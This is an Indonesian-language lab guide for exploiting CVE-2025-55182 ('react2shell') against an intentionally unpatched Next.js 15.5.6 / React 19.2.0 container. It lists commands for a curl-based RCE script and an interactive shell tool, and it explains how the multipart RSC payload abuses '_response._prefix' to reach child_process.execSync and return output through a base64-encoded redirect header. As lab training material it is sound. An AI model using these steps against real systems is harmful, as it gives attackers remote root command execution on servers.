# Lab B — react2shell (CVE-2025-55182)

Target Next.js **15.5.6** + React **19.2.0** yang sengaja belum di-patch, dan tool [xalgord/React2Shell](https://github.com/xalgord/React2Shell).

> Patch: Next.js ≥ 15.5.7 / 16.0.7 dan React ≥ 19.2.3. Jangan gunakan versi ini di luar lab.

## Menjalankan

```bash
# dependency tool (host) -- Ubuntu 24.04: paket apt menghindari PEP 668
sudo apt install -y python3-requests
python3 -c "import requests; print(requests.__version__)"

# target
docker compose up -d --build
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:3005/   # 200
```

## Menguji

### Cara 1 — manual dengan `curl` (tanpa tool)

```bash
./manual-rce.sh "id"                 # kirim payload CVE-2025-55182 via curl
./manual-rce.sh "whoami"
./manual-rce.sh "cat /etc/hostname"
```

Script membangun body multipart RSC (`Next-Action: x` + `_response._prefix`), mengirimnya dengan `curl --data-binary`, lalu mendecode base64 dari header `X-Action-Redirect`. Contoh isi `manual-rce.sh` (blok langkah 2) juga ditampilkan utuh di [`../PANDUAN.md`](../PANDUAN.md) bagian 8.2.

### Cara 2 — dengan tool `react2shell.py`

Interaktif:

```bash
python3 tools/react2shell.py -u http://127.0.0.1:3005/
# coba: id, whoami, pwd, uname -a, .download /etc/hostname evidence/downloaded/hostname.txt, .exit
```

Otomatis:

```bash
./test-react2shell.sh                    # hasil -> evidence/react2shell-hasil-uji.txt
cat evidence/react2shell-hasil-uji.txt
```

Output kunci yang diharapkan: `uid=0(root) gid=0(root) ...`, `pwd` = `/app`, OS Alpine Linux, `.download` menghasilkan file 13 byte.

## Cara kerja tool (ringkas)

1. Kirim `POST /` dengan header `Next-Action: x` dan body multipart bertanda `------WebKitFormBoundary...`.
2. Payload RSC memanipulasi `_response._prefix` agar `child_process.execSync(<cmd>)` jalan di Node.
3. Output dienkripsi base64 dan dikirim lewat header `X-Action-Redirect: /login?a=<base64>;307;`.
4. Tool mendekode base64 dan menampilkan sebagai prompt shell interaktif.

Perintah khusus: `.root` (toggle `sudo -i`), `.download <remote> [local]`, `.save`, `.help`, `.exit`.

## Membersihkan

```bash
docker compose down -v
```
